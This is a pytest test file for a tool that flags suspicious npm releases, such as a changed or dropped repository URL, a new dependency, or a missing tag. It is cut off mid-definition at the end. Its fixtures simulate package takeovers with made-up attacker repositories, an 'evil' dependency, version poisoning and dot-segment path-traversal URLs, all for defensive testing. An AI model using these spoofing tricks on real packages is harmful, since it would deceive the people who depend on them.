"""Ticket 13f (Q-13d-D, builder decision): the repository rule splits by severity.
Changed URL, both present: full level. Dropped (base has one, new has none): REVIEW only.
Neither has one: no fire. Records: the labelled test package and the axios replay, edited
in memory per test."""
import json

import pytest

from release_world import DEMO, REPLAY, TESTPKG, text
from pagelog import release
from pagelog.core import config, store
from pagelog.core.interfaces import WatchConfig
from pagelog.release import flow, rules, urls
from pagelog.verify import recheck


TAGS = ["v1.0.0", "v1.0.1"]
W = WatchConfig(slug="pagelog-test-package", kind="npm", npm_package="pagelog-test-package")
AXIOS_TAGS = ["v1.14.0", "v1.13.6", "v1.13.5", "v0.30.3"]

# Q-13f-3: (a) a lone drop is flagged, (b) it is not. `rules.DROP_ALONE` is the one switch.
SWITCH = pytest.mark.parametrize("drop_alone", [(), ("repository_dropped",)], ids=["a", "b"])


@pytest.fixture
def switch(request, monkeypatch):
    monkeypatch.setattr(rules, "DROP_ALONE", request.param)
    return request.param


def pkg():
    """1.0.1 equals 1.0.0 except the version, so no other rule fires."""
    doc = rules.load(TESTPKG.read_bytes())
    doc["versions"]["1.0.1"] = {**doc["versions"]["1.0.0"], "version": "1.0.1"}
    return doc


def fired(doc):
    return sorted({f["rule"] for f in rules.flags_for(doc, "1.0.1", TAGS)})


def test_a_changed_repository_fires_at_full_level():
    doc = pkg()
    doc["versions"]["1.0.1"]["repository"] = "github:attacker1/pkg"
    assert fired(doc) == ["repository_changed"]
    assert rules.outcome(doc, TAGS)["verdict"] == "ALERT"


@pytest.mark.parametrize("switch", [(), ("repository_dropped",)], ids=["a", "b"], indirect=True)
def test_a_dropped_repository_gives_review_and_says_repository_dropped(switch):
    doc = pkg()
    del doc["versions"]["1.0.1"]["repository"]
    flags = rules.flags_for(doc, "1.0.1", TAGS)
    assert [f["rule"] for f in flags] == ["repository_dropped"]
    assert any("repository dropped" in e for e in flags[0]["evidence"])
    out = rules.outcome(doc, TAGS)
    assert out["verdict"] == "REVIEW" and out["bad"] is None \
        and out["flagged"] == ([] if switch else ["1.0.1"])


def test_no_repository_on_either_side_does_not_fire():
    doc = pkg()
    for v in ("1.0.0", "1.0.1"):
        del doc["versions"][v]["repository"]
    assert fired(doc) == []


def test_a_base_without_a_repository_and_a_new_one_with_one_does_not_fire():
    """Q-13f-1 (assumption): only a drop or a change fires; a repository that appears does not."""
    doc = pkg()
    del doc["versions"]["1.0.0"]["repository"]
    assert fired(doc) == []


def test_a_drop_with_a_full_level_rule_gives_the_usual_alert():
    doc = pkg()
    del doc["versions"]["1.0.1"]["repository"]
    doc["versions"]["1.0.1"]["dependencies"] = {"evil": "1.0.0"}
    out = rules.outcome(doc, TAGS)
    assert fired(doc) == ["new_dependency", "repository_dropped"]
    assert out["verdict"] == "ALERT" and out["bad"] == "1.0.1"


def test_the_axios_replay_fires_exactly_its_three_rules_and_not_this_one():
    got = sorted({f["rule"] for f in rules.suspect(REPLAY.read_bytes(), AXIOS_TAGS)})
    assert got == ["new_dependency", "no_matching_tag", "trusted_publisher_dropped"]


def test_a_receipt_from_a_drop_rechecks_pass(world):
    config.set_value("demo_repo", DEMO)
    doc = json.loads(TESTPKG.read_text())
    doc["versions"]["1.0.1"] = {**doc["versions"]["1.0.0"], "version": "1.0.1"}
    del doc["versions"]["1.0.1"]["repository"]
    world.record, world.tags = doc, TAGS
    r = release.dispatch(W)
    assert r["verdict"] == "REVIEW" and r["package"]["rules_fired"] == ["repository_dropped"]
    assert recheck(store.read_cache(r["watch"], r["copy_filename"]), None, r)["result"] == "PASS"


# ---------- review fixes: text, the dropped version stays unflagged, case ----------


def _state(state):
    p = flow._seen_path(W.slug)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(json.dumps(state))


def _json_pkg(drop=True):
    doc = json.loads(TESTPKG.read_text())
    doc["versions"]["1.0.1"] = {**doc["versions"]["1.0.0"], "version": "1.0.1"}
    if drop:
        del doc["versions"]["1.0.1"]["repository"]
    return doc


def test_the_rule_text_of_a_drop_alone_says_repository_dropped_only(world):
    config.set_value("demo_repo", DEMO)
    world.record, world.tags = _json_pkg(), TAGS
    r = release.dispatch(W)
    assert r["rule"] == "repository dropped: 1.0.1"


def test_a_drop_plus_a_removed_flagged_version_names_each_version_once(world):
    config.set_value("demo_repo", DEMO)
    world.record, world.tags = _json_pkg(), TAGS
    _state({"target": "1.0.0", "rules": [], "versions": ["1.0.0", "1.0.2"], "flagged": ["1.0.2"], "judged": ["1.0.0", "1.0.2"]})
    r = release.dispatch(W)
    assert r["rule"] == "version removed: 1.0.2; repository dropped: 1.0.1"


def _with_102(doc, **deps):
    doc["versions"]["1.0.2"] = {**doc["versions"]["1.0.1"], "version": "1.0.2"}
    if deps:
        doc["versions"]["1.0.2"]["dependencies"] = deps
    doc["dist-tags"]["latest"] = "1.0.2"
    return doc


STATE = {"target": "1.0.1", "versions": ["1.0.0", "1.0.1"], "flagged": [], "judged": ["1.0.0", "1.0.1"]}   # after the drop


def _state_after_drop():
    return rules.outcome(rules.load(json.dumps(_json_pkg())), TAGS)["flagged"]


@pytest.mark.parametrize("switch", [(), ("repository_dropped",)], ids=["a", "b"], indirect=True)
def test_a_copy_of_a_dropped_version(switch):
    """(b): the dropped version is not flagged, so its copy gives no second review. (a): it is
    flagged, the base is 1.0.0, and the copy drops again: one REVIEW per release."""
    first = rules.outcome(rules.load(json.dumps(_json_pkg())), TAGS)
    assert first["verdict"] == "REVIEW" and first["flagged"] == ([] if switch else ["1.0.1"])
    doc = _with_102(_json_pkg())
    state = {"target": "1.0.1", "versions": ["1.0.0", "1.0.1"], "flagged": first["flagged"], "judged": ["1.0.0", "1.0.1"]}
    out = rules.outcome(rules.load(json.dumps(doc)), TAGS + ["v1.0.2"], state)
    assert (out["verdict"], out["fired"]) == (("IGNORED", []) if switch
                                              else ("REVIEW", ["repository_dropped"]))


@pytest.mark.parametrize("switch", [(), ("repository_dropped",)], ids=["a", "b"], indirect=True)
def test_a_bad_dependency_after_a_drop_gives_alert(switch):
    """(b): the base is the dropped 1.0.1 and it is the pin target. (a): the base is 1.0.0 (the
    drop fires again, with the dependency) and the pin target is 1.0.0."""
    doc = _with_102(_json_pkg(), evil="1.0.0")
    state = {"target": "1.0.1", "versions": ["1.0.0", "1.0.1"], "flagged": _state_after_drop(), "judged": ["1.0.0", "1.0.1"]}
    out = rules.outcome(rules.load(json.dumps(doc)), TAGS + ["v1.0.2"], state)
    assert out["verdict"] == "ALERT" and out["bad"] == "1.0.2"
    assert out["good"] == ("1.0.1" if switch else "1.0.0")
    assert [(f["rule"], f["previous"]) for f in out["flags"]] == (
        [("new_dependency", "1.0.1")] if switch else
        [("new_dependency", "1.0.0"), ("repository_dropped", "1.0.0")])


@pytest.mark.parametrize("switch", [(), ("repository_dropped",)], ids=["a", "b"], indirect=True)
def test_the_pin_target_with_no_state(switch):
    doc = _with_102(rules.load(json.dumps(_json_pkg())), evil="1.0.0")
    out = rules.outcome(doc, TAGS + ["v1.0.2"])
    # Q-13f-15: a first check pins only a base that has a tag and the repository of its own
    # predecessor; here the base 1.0.1 dropped the repository, so there is no pin
    assert out["verdict"] == "ALERT" and out["good"] is None


def test_github_owner_and_repo_ignore_case():
    doc = pkg()
    doc["versions"]["1.0.0"]["repository"] = "github:Example-Owner/Pagelog-Test-Package"
    assert fired(doc) == []
    doc["versions"]["1.0.0"]["repository"] = "git+https://gitlab.com/A/B.git"
    doc["versions"]["1.0.1"]["repository"] = "git+https://gitlab.com/a/b.git"
    assert fired(doc) == ["repository_changed"]


# ---------- the reference: the last version that named a repository ----------


A = "github:example-owner/pagelog-test-package"
B = "github:attacker1/pkg"
HINT = ("If the project announced this move (check its old repository or release notes): "
        "pagelog watch accept-repo pagelog-test-package attacker1/pkg")
ALLTAGS = [f"v1.0.{i}" for i in range(4)]


def _series(*repos):
    """1.0.0, 1.0.1, ... equal but for `repository` (None = no field)."""
    doc = rules.load(TESTPKG.read_bytes())
    base = doc["versions"]["1.0.0"]
    doc["versions"] = {}
    for i, r in enumerate(repos):
        m = {**base, "version": f"1.0.{i}"}
        m.pop("repository", None)
        if r:
            m["repository"] = r
        doc["versions"][f"1.0.{i}"] = m
    doc["dist-tags"]["latest"] = f"1.0.{len(repos) - 1}"
    return doc


def _walk(doc, n):
    """The check run after each release from 1.0.1 on: (verdict, rules) per step."""
    out, state = [], None
    for i in range(1, n):
        part = {**doc, "versions": {k: v for k, v in doc["versions"].items()
                                    if int(k[-1]) <= i}, "dist-tags": {"latest": f"1.0.{i}"}}
        o = rules.outcome(part, ALLTAGS, state)
        out.append((o["verdict"], o["fired"], [f["evidence"] for f in o["flags"]]))
        state = {"target": f"1.0.{i}", "versions": rules.releases(part), "flagged": o["flagged"], "judged": rules.releases(part)}
    return out


@pytest.mark.parametrize("switch", [(), ("repository_dropped",)], ids=["a", "b"], indirect=True)
def test_a_none_none_b_reviews_then_nothing_then_changed_against_a(switch):
    """Under (a) the second check compares with 1.0.0 and drops again; (b) gives no fire."""
    got = _walk(_series(A, None, None, B), 4)
    assert got[0][:2] == ("REVIEW", ["repository_dropped"])
    assert got[1][:2] == (("IGNORED", []) if switch else ("REVIEW", ["repository_dropped"]))
    assert got[2][:2] == ("ALERT", ["repository_changed"])
    assert got[2][2] == [["repository attacker1/pkg differs from example-owner/pagelog-test-package at 1.0.0",
                          HINT]]


@pytest.mark.parametrize("switch", [(), ("repository_dropped",)], ids=["a", "b"], indirect=True)
def test_a_none_a_reviews_then_nothing(switch):
    got = _walk(_series(A, None, A), 3)
    assert got[0][:2] == ("REVIEW", ["repository_dropped"]) and got[1][:2] == ("IGNORED", [])


def test_a_b_b_fires_on_both_b_versions_each_against_a_and_the_repeat_says_still():
    """The two B releases are new together: both compare with A, the reference."""
    state = {"target": "1.0.0", "versions": ["1.0.0"], "flagged": [], "judged": ["1.0.0"]}
    flags = [f for f in rules.check(_series(A, B, B), ALLTAGS, state) if f["rule"] == "repository_changed"]
    assert [(f["version"], f["evidence"]) for f in flags] == [
        ("1.0.1", ["repository attacker1/pkg differs from example-owner/pagelog-test-package at 1.0.0",
                   HINT]),
        ("1.0.2", ["repository still attacker1/pkg, first changed in 1.0.1", HINT])]


def test_the_same_repository_in_other_spellings_does_not_fire():
    for old, new in [("git+https://github.com/x/y.git", "github:x/y"),
                     ({"type": "git", "url": "git@github.com:x/y.git"}, "https://github.com/X/Y"),
                     ("git+ssh://git@github.com/x/y.git", "x/y"),
                     ("https://GitLab.com/a/b.git/", "git@gitlab.com:a/b.git"),
                     ("gitlab:a/b", "git+https://gitlab.com/a/b")]:
        assert fired(_series(old, new)) == [], (old, new)
    assert fired(_series("https://gitlab.com/a/b", "https://gitlab.com/A/b")) == ["repository_changed"]


# ---------- the reference: one pass per check, the same as a scan per version ----------

def _slow_reference(doc, last):
    """The highest unflagged version the last check saw (not above its target) that names a
    repository, by a plain scan; the first release above it with each repository."""
    top = rules.semver_key(last["target"])
    ok = [x for x in last["judged"] if x in doc["versions"] and x not in last["flagged"]
          and rules.semver_key(x) <= top and rules._repo(doc["versions"][x])]
    if not ok:
        return None
    rv = max(ok, key=rules.semver_key)
    firsts = {}
    for x in sorted(doc["versions"], key=rules.semver_key):
        if rules.semver_key(x) > rules.semver_key(rv) and rules._repo(doc["versions"][x]):
            firsts.setdefault(rules._key(doc["versions"][x]), x)
    return rv, doc["versions"][rv], firsts


def test_the_reference_equals_the_slow_scan_and_check_uses_it_on_random_histories():
    import random
    rnd, alphabet = random.Random(13), [A, B, None, "gitlab:a/b", "git@github.com:Example-Owner/pagelog-test-package.git"]
    for _ in range(300):
        n = rnd.randint(3, 12)
        doc = _series(*[rnd.choice(alphabet) for _ in range(n)])
        k = rnd.randint(1, n - 1)
        seen = [f"1.0.{i}" for i in range(k)]
        state = {"target": seen[-1], "versions": seen, "judged": seen,
                 "flagged": [x for x in seen if rnd.random() < 0.4]}
        assert rules.reference(doc, state) == _slow_reference(doc, state)
        if rules.no_clean_base(doc, state):
            continue
        ref, b = _slow_reference(doc, state), rules.walk_base(doc, state)
        want = [f for x in rules.new_versions(doc, state)
                for f in rules.flags_for(doc, x, ALLTAGS, b, None, ref, "")]
        assert rules.check(doc, ALLTAGS, state) == want


# ---------- two checks in a row (E1, E2) and the tag read ----------

@pytest.mark.parametrize("switch", [(), ("repository_dropped",)], ids=["a", "b"], indirect=True)
def test_two_checks_a_drop_then_a_new_url_fires_against_the_last_named_and_reads_the_tags(
        world, switch, monkeypatch):
    config.set_value("demo_repo", DEMO)
    doc = json.loads(TESTPKG.read_text())
    base = doc["versions"]["1.0.0"]
    doc["versions"] = {"1.0.0": base, "1.0.1": {**base, "version": "1.0.1"}}
    world.record, world.tags = doc, TAGS + ["v1.0.2", "v1.0.3"]
    _state({"target": "1.0.1", "rules": [], "versions": ["1.0.0", "1.0.1"], "flagged": [],
            "judged": ["1.0.0", "1.0.1"]})
    drop = {**base, "version": "1.0.2"}
    del drop["repository"]
    doc["versions"]["1.0.2"] = drop
    doc["dist-tags"]["latest"] = "1.0.2"
    r1 = release.dispatch(W)
    assert r1["verdict"] == "REVIEW" and r1["package"]["rules_fired"] == ["repository_dropped"]
    world.calls.clear()
    doc["versions"]["1.0.3"] = {**drop, "version": "1.0.3", "repository": "github:attacker1/pagelog-test-package"}
    doc["dist-tags"]["latest"] = "1.0.3"
    monkeypatch.setenv("PAGELOG_NOW", "2026-11-28T10:40:00Z")
    world.script = [text("1.0.3 changes the repository.", 1)]
    r2 = release.dispatch(W)
    assert r2["package"]["rules_fired"] == ["repository_changed"]
    assert any("example-owner/pagelog-test-package" in c and "/tags" in c for c in world.calls)
    ev = r2["package"]["evidence"]
    assert urls.release_page_urls(doc, {"target": "1.0.2", "versions": ["1.0.0", "1.0.1", "1.0.2"], "judged": ["1.0.0", "1.0.1", "1.0.2"],
                                        "flagged": [] if switch else ["1.0.2"]})[0] == \
        "https://github.com/example-owner/pagelog-test-package/releases"
    assert any("differs from example-owner/pagelog-test-package at 1.0.1" in e for e in ev)


def test_host_case_a_tree_path_and_a_trailing_space_still_name_the_github_repository():
    for raw in ("https://GitHub.com/A/B", "https://github.com/A/B/tree/main", "git+https://github.com/A/B.git ",
                "https://github.com/A/B/"):
        assert rules._repo({"repository": raw}) == "A/B", raw
        assert rules._key({"repository": raw}) == rules._key({"repository": "github:a/b"})


# ---------- speed: no sort per fire; dot segments never resolve ----------

def _moving(n, every):
    """n releases; the repository moves to a new owner every `every` releases."""
    repos = [f"github:owner{i // every}/pkg" for i in range(n)]
    return _series(*repos)


def test_the_number_of_sorts_does_not_grow_with_the_history(monkeypatch):
    calls = []
    real = rules.releases
    monkeypatch.setattr(rules, "releases", lambda d: calls.append(1) or real(d))
    counts = []
    for n in (60, 240):
        doc = _moving(n, 5)
        seen = [f"1.0.{i}" for i in range(n - 15)]   # 15 new releases, the repository moves in them
        state = {"target": seen[-1], "versions": seen, "flagged": [], "judged": seen}
        del calls[:]
        out = rules.outcome(doc, [f"v1.0.{i}" for i in range(n)], state)
        assert "repository_changed" in out["fired"]
        counts.append(len(calls))
    assert counts[0] == counts[1], counts


def test_a_dot_segment_is_never_resolved():
    for raw in ("https://github.com/x/y/../../attacker/z", "https://github.com/x/y/%2e%2e/z",
                "https://github.com/x/y/%2E%2E", "https://gitlab.com/x/y/./z", "gitlab:x/../y"):
        assert rules._key({"repository": raw}) != rules._key({"repository": "github:x/y"}), raw
    assert rules._repo({"repository": "https://github.com/x/y/../../attacker/z"}).startswith("https://")


# ---------- poisoning: a low version nobody uses must not become the reference ----------

def _poison_doc(*, last_dep=False):
    doc = json.loads(TESTPKG.read_text())
    base = doc["versions"]["1.0.0"]
    doc["versions"] = {"0.0.1": {**base, "version": "0.0.1", "repository": B},
                       "1.0.0": base, "1.0.1": {**base, "version": "1.0.1"},
                       "1.0.2": {**base, "version": "1.0.2", "repository": B}}
    if last_dep:
        doc["versions"]["1.0.2"]["dependencies"] = {"evil": "1.0.0"}
    doc["dist-tags"]["latest"] = "1.0.2"
    return doc


def _tag_calls(world):
    return [c for c in world.calls if "/tags" in c]


def test_poison_single_check_a_low_version_with_the_attackers_repository(world):
    config.set_value("demo_repo", DEMO)
    world.record = _poison_doc()
    world.tags = [f"v{v}" for v in world.record["versions"]]
    _state({"target": "1.0.1", "rules": [], "versions": ["1.0.0", "1.0.1"], "flagged": [], "judged": ["1.0.0", "1.0.1"]})
    world.script = [text("the repository moved.", 1)]
    r = release.dispatch(W)
    assert "repository_changed" in r["package"]["rules_fired"]
    assert any("example-owner/pagelog-test-package" in c for c in _tag_calls(world))
    assert r["package"]["good"] != "0.0.1"


def test_poison_two_checks_the_low_version_first_then_the_move_with_a_bad_dependency(
        world, monkeypatch):
    config.set_value("demo_repo", DEMO)
    full = _poison_doc(last_dep=True)
    world.record = {**full, "versions": {k: v for k, v in full["versions"].items() if k != "1.0.2"},
                    "dist-tags": {"latest": "1.0.1"}}
    world.tags = [f"v{v}" for v in full["versions"]]
    _state({"target": "1.0.1", "rules": [], "versions": ["1.0.0", "1.0.1"], "flagged": [], "judged": ["1.0.0", "1.0.1"]})
    release.dispatch(W)
    world.calls.clear()
    world.record = full
    monkeypatch.setenv("PAGELOG_NOW", "2026-11-28T10:40:00Z")
    world.script = [text("the repository moved.", 1)]
    r = release.dispatch(W)
    assert "repository_changed" in r["package"]["rules_fired"]
    assert any("example-owner/pagelog-test-package" in c for c in _tag_calls(world))
    assert r["package"]["good"] != "0.0.1"


# ---------- a malformed state is no state ----------

@pytest.mark.parametrize("bad_state", [
    {"target": "1.0.1", "versions": ["1.0.0", {"v": "1.0.1"}], "flagged": []},
    {"target": "1.0.1", "versions": ["1.0.0", "1.0.1"], "flagged": [["1.0.1"]]},
    {"target": "1.0.1", "versions": ["1.0.0", 7], "flagged": []},
    {"target": "1.0.1", "versions": "1.0.0", "flagged": []},
    {"target": "1.0.1", "versions": ["1.0.0", "1.0.1"], "flagged": "1.0.1"},
    ["1.0.0"],
])
def test_a_malformed_state_takes_the_no_state_path(bad_state):
    doc = _series(A, A, B)
    want = rules.outcome(doc, ALLTAGS, None)
    assert want["fired"] == ["repository_changed"]
    assert rules.outcome(doc, ALLTAGS, bad_state) == want
    assert rules.check(doc, ALLTAGS, bad_state) == rules.check(doc, ALLTAGS, None)
    assert rules.base(doc, bad_state) == "1.0.1" and rules.new_versions(doc, bad_state) == []
    assert rules.tag_repo(doc, bad_state) == rules.tag_repo(doc, None)


# ---------- Q-13f-11: the reference and the base come from judged versions only ----------

def _series_doc(spec, dep=None):
    doc = json.loads(TESTPKG.read_text())
    base = doc["versions"]["1.0.0"]
    doc["versions"] = {}
    for v, r in spec:
        m = {**base, "version": v, "repository": r}
        doc["versions"][v] = m
    doc["dist-tags"]["latest"] = spec[-1][0]
    if dep:
        doc["versions"][spec[-1][0]]["dependencies"] = {dep: "1.0.0"}
    return doc


NO_TAGS = "; tag rule not run: no judged repository to read tags from"
C1 = [("1.0.0", A), ("1.0.1", A), ("1.0.2", B), ("1.0.3", A)]


def _with_demo(world):
    world.demo = {"package.json": json.dumps({"name": "d", "dependencies": {
        "pagelog-test-package": "^1.0.0"}}, indent=2) + "\n",
        "package-lock.json": json.dumps({"name": "d", "lockfileVersion": 3, "packages": {
            "": {"name": "d", "dependencies": {"pagelog-test-package": "^1.0.0"}},
            "node_modules/pagelog-test-package": {"version": "1.0.1"}}}, indent=2) + "\n"}
    world.runner_out = {n: t.replace('"^1.0.0"', '"1.0.1"') for n, t in world.demo.items()}


def _saved(world):
    return json.loads(flow._seen_path(W.slug).read_text())


@pytest.mark.parametrize("dep", [None, "evil"], ids=["C2", "C3"])
def test_c1_then_c2_or_c3_is_unknown_with_no_read_from_an_unjudged_repository(world, monkeypatch, dep):
    config.set_value("demo_repo", DEMO)
    _with_demo(world)
    world.record = _series_doc(C1)
    world.tags = [f"v1.0.{i}" for i in range(6)]
    world.script = [text("1.0.3 changes the repository.", 1)]
    r1 = release.dispatch(W)   # a first check where the repository moved: no pin, so no state
    assert r1["package"]["rules_fired"] == ["repository_changed"]
    assert r1["verdict"] != "IGNORED" and r1["package"]["good"] is None   # never ignored, never a pin
    assert "repository differs between 1.0.2 and 1.0.3; Pagelog has not judged either one" in r1["package"]["evidence"]
    o = rules.outcome(world.record, world.tags)
    _state({"target": "1.0.3", "rules": o["fired"], "versions": rules.releases(world.record),
            "flagged": o["flagged"], "judged": rules.judged_now(world.record, None, world.tags)})
    state = _saved(world)
    assert state["judged"] == []   # Q-13f-18: neither the base 1.0.2 nor the target is judged
    world.calls.clear()
    world.record = _series_doc(C1 + [("1.0.4", B)], dep)
    monkeypatch.setenv("PAGELOG_NOW", "2026-11-28T10:40:00Z")
    r2 = release.dispatch(W)
    assert r2["verdict"] == "UNKNOWN" and r2["rule"] == rules.NO_CLEAN_JUDGED.replace("<watch>", W.slug) + NO_TAGS
    assert not _tag_calls(world) and not any("attacker1" in c for c in world.calls)
    assert all("attacker1" not in u for u in urls.release_page_urls(world.record, state))
    assert rules.tag_repo(world.record, state) is None


def test_a_clean_first_check_is_judged_and_the_next_check_uses_it_as_the_reference(world, monkeypatch):
    config.set_value("demo_repo", DEMO)
    world.record = _series_doc([("1.0.0", A), ("1.0.1", A)])
    world.tags = [f"v1.0.{i}" for i in range(4)]
    r1 = release.dispatch(W)
    assert r1["verdict"] == "IGNORED"
    state = _saved(world)
    assert state["judged"] == ["1.0.0", "1.0.1"] and state["flagged"] == []
    world.calls.clear()
    world.record = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", B)])
    monkeypatch.setenv("PAGELOG_NOW", "2026-11-28T10:40:00Z")
    world.script = [text("1.0.2 changes the repository.", 1)]
    r2 = release.dispatch(W)
    assert r2["package"]["rules_fired"] == ["repository_changed"]
    assert any("example-owner/pagelog-test-package" in c for c in _tag_calls(world))
    assert rules.reference(world.record, state)[0] == "1.0.1"


def test_a_state_without_judged_takes_the_first_check_path():
    """Q-13f-14: a pointer from before `judged` is read as no state, so old receipts re-check as
    first checks and nothing is read from versions nobody judged."""
    doc = _series_doc(C1 + [("1.0.4", B)])
    legacy = {"target": "1.0.3", "versions": rules.releases(doc)[:4], "flagged": ["1.0.3"]}
    tags = [f"v1.0.{i}" for i in range(5)]
    assert rules.outcome(doc, tags, legacy) == rules.outcome(doc, tags, None)
    assert rules.tag_repo(doc, legacy) == rules.tag_repo(doc, None) and rules.base(doc, legacy) == "1.0.3"
    assert rules.outcome(doc, [], {**legacy, "judged": ["bad", 7]}) == rules.outcome(doc, [], None)


# ---------- Q-13f-11, the first-check pin and the UNKNOWN findings ----------

AXIOS_W = WatchConfig(slug="axios", kind="npm", npm_package="axios")
BASE_LINE = "1.14.0: not judged by Pagelog before; matching tag: yes; trusted publisher: {}"


def test_the_axios_first_check_pins_the_base_with_both_facts(world):
    from release_world import axios_script
    world.script = axios_script()
    r = release.dispatch(AXIOS_W)
    assert r["verdict"] == "ALERT" and r["package"]["good"] == "1.14.0"
    assert BASE_LINE.format("yes") in r["package"]["evidence"]
    assert recheck(store.read_cache(r["watch"], r["copy_filename"]), None, r)["result"] == "PASS"


def test_a_base_with_no_tag_gets_no_pin(world):
    from release_world import axios_script
    world.tags = [t for t in world.tags if t != "v1.14.0"]
    world.script = axios_script()
    r = release.dispatch(AXIOS_W)
    assert r["verdict"] == "UNKNOWN" and r["package"]["good"] is None
    assert "no judged clean version to pin" in r["rule"] and not world.cards


def test_a_base_with_a_tag_and_no_trusted_publisher_pins_and_says_no(world):
    from release_world import axios_script
    world.record["versions"]["1.14.0"]["_npmUser"].pop("trustedPublisher")
    world.script = axios_script()
    r = release.dispatch(AXIOS_W)
    assert r["verdict"] == "ALERT" and r["package"]["good"] == "1.14.0"
    assert BASE_LINE.format("no") in r["package"]["evidence"]


def test_unknown_still_runs_the_rules_that_need_no_reference():
    doc = _series_doc(C1 + [("1.0.4", B)])
    doc["versions"]["1.0.3"]["_npmUser"] = {"trustedPublisher": {"id": "gh"}}
    doc["versions"]["1.0.3"]["dist"] = {"attestations": {"provenance": {"x": 1}}}
    state = {"target": "1.0.3", "versions": rules.releases(doc)[:4], "flagged": ["1.0.2", "1.0.3"],
             "judged": ["1.0.2", "1.0.3"]}
    o = rules.outcome(doc, ["v1.0.0", "v1.0.1", "v1.0.2", "v1.0.3"], state)   # no tag for 1.0.4
    assert o["verdict"] == "UNKNOWN" and o["stopped"].startswith(rules.NO_CLEAN_JUDGED)
    assert o["fired"] == ["no_matching_tag", "trusted_publisher_dropped"]
    assert "found: no tag 1.0.4" in o["stopped"] and "1.0.3 had a trusted publisher" in o["stopped"]


def test_a_base_with_no_tag_is_not_judged_and_the_next_release_gives_unknown():
    """Q-13f-12 (c): on a first check the base joins `judged` only if it is pinnable."""
    doc = _series_doc([("1.0.0", A), ("1.0.1", A)])
    tags_without_base = ["v1.0.1"]
    assert rules.judged_now(doc, None, tags_without_base) == ["1.0.1"]
    assert rules.judged_now(doc, None, ["v1.0.0", "v1.0.1"]) == ["1.0.0", "1.0.1"]
    assert rules.judged_now(_series_doc(C1), None, [f"v1.0.{i}" for i in range(4)]) == []   # a takeover
    state = {"target": "1.0.1", "versions": ["1.0.0", "1.0.1"], "flagged": ["1.0.1"], "judged": ["1.0.1"]}
    nxt = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", A)])
    out = rules.outcome(nxt, ["v1.0.1", "v1.0.2"], state)
    assert out["verdict"] == "UNKNOWN" and out["stopped"].startswith(rules.NO_CLEAN_JUDGED)


# ---------- SF1: tag_repo only ever names a judged, unflagged version's repository ----------

def _repos_of(doc, versions):
    return {urls.repo_of(doc["versions"][x]) for x in versions}


def test_a_first_check_where_the_repository_moved_reads_no_tags_and_no_page():
    doc = _series_doc(C1)
    assert rules.tag_repo(doc, None) is None
    assert urls.release_page_urls(doc, None) == ["https://www.npmjs.com/package/pagelog-test-package"]


def test_c1b_nothing_new_after_c1_reads_nothing_from_the_attacker():
    doc = _series_doc(C1)
    tags = [f"v1.0.{i}" for i in range(4)]
    state = {"target": "1.0.3", "versions": rules.releases(doc), "flagged": ["1.0.3"],
             "judged": rules.judged_now(doc, None, tags)}
    assert state["judged"] == []
    assert rules.base(doc, state) is None and rules.tag_repo(doc, state) is None
    assert all("attacker1" not in u for u in urls.release_page_urls(doc, state))
    out = rules.outcome(doc, tags, state)
    assert out["verdict"] == "UNKNOWN" and out["stopped"].startswith(rules.NO_CLEAN_JUDGED)


def test_c1c_the_attacker_cannot_move_the_verdict_through_the_tag_list(world):
    """The tag list is not read at all, so a list without v1.0.3 changes nothing."""
    config.set_value("demo_repo", DEMO)
    world.record = _series_doc(C1)
    tags = [f"v1.0.{i}" for i in range(4)]
    _state({"target": "1.0.3", "rules": [], "versions": rules.releases(world.record),
            "flagged": ["1.0.3"], "judged": ["1.0.3"]})
    world.tags = ["v1.0.2"]   # what the attacker's repository would serve
    r = release.dispatch(W)
    assert r["verdict"] == "UNKNOWN" and "no_matching_tag" not in r["package"]["rules_fired"]
    assert not _tag_calls(world) and not any("attacker1" in c for c in world.calls)


def test_tag_repo_is_a_judged_unflagged_repository_or_none_on_random_states():
    import random
    rnd = random.Random(7)
    alphabet = [A, B, None, "gitlab:a/b"]
    for _ in range(400):
        n = rnd.randint(3, 10)
        doc = _series_doc([(f"1.0.{i}", rnd.choice(alphabet) or "") for i in range(n)])
        k = rnd.randint(1, n)
        seen = [f"1.0.{i}" for i in range(k)]
        judged = [x for x in seen if rnd.random() < 0.6]
        state = {"target": seen[-1], "versions": seen, "flagged": [x for x in judged if rnd.random() < 0.4],
                 "judged": judged}
        clean = [x for x in judged if x not in state["flagged"]]
        got = rules.tag_repo(doc, state)
        assert got is None or got in _repos_of(doc, clean), (state, got)


# ---------- Q-13f-13: the live flow on UNKNOWN; Q-13f-15: a takeover base is not judged ----------

def test_the_live_flow_on_unknown_runs_the_free_rules_and_says_the_tag_rule_did_not_run(world, monkeypatch):
    config.set_value("demo_repo", DEMO)
    doc = _series_doc(C1 + [("1.0.4", B)])
    doc["versions"]["1.0.3"]["_npmUser"] = {"trustedPublisher": {"id": "gh"}}
    doc["versions"]["1.0.3"]["dist"] = {"attestations": {"provenance": {"x": 1}}}
    world.record, world.tags = doc, ["v1.0.2"]   # what a read of the attacker's repository would serve
    _state({"target": "1.0.3", "rules": [], "versions": rules.releases(doc)[:4],
            "flagged": ["1.0.3"], "judged": ["1.0.3"]})
    r = release.dispatch(W)
    assert r["verdict"] == "UNKNOWN" and r["rule"].startswith(rules.NO_CLEAN_JUDGED.replace("<watch>", W.slug))
    assert r["rule"].endswith("; found: " + r["package"]["evidence"][0] + NO_TAGS)
    assert r["package"]["rules_fired"] == ["trusted_publisher_dropped"]
    assert not _tag_calls(world) and not any("attacker1" in c for c in world.calls)


def test_a_takeover_base_is_not_judged_and_not_pinned():
    """1.0.1 A, 1.0.2 B, 1.0.3 B: 1.0.2 has a tag but its repository differs from its own
    predecessor's, so it is not judged and not pinned."""
    doc = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", B), ("1.0.3", B)])
    tags = [f"v1.0.{i}" for i in range(4)]
    assert rules.pinnable_base(doc, tags, "1.0.3") is None
    assert rules.judged_now(doc, None, tags) == []   # Q-13f-18: the takeover judges nothing
    doc["versions"]["1.0.3"]["dependencies"] = {"evil": "1.0.0"}
    out = rules.outcome(doc, tags)
    assert out["verdict"] == "ALERT" and out["good"] is None and out["pin_note"] == "no judged clean version to pin"
    ok = _series_doc([("1.0.0", A), ("1.0.1", A), ("1.0.2", A)])
    assert rules.pinnable_base(ok, tags[:3], "1.0.2") == "1.0.1"


# ---------- Q-13f-8: `accepted_repository` is read, never written by 13f ----------

def _abb(accepted):
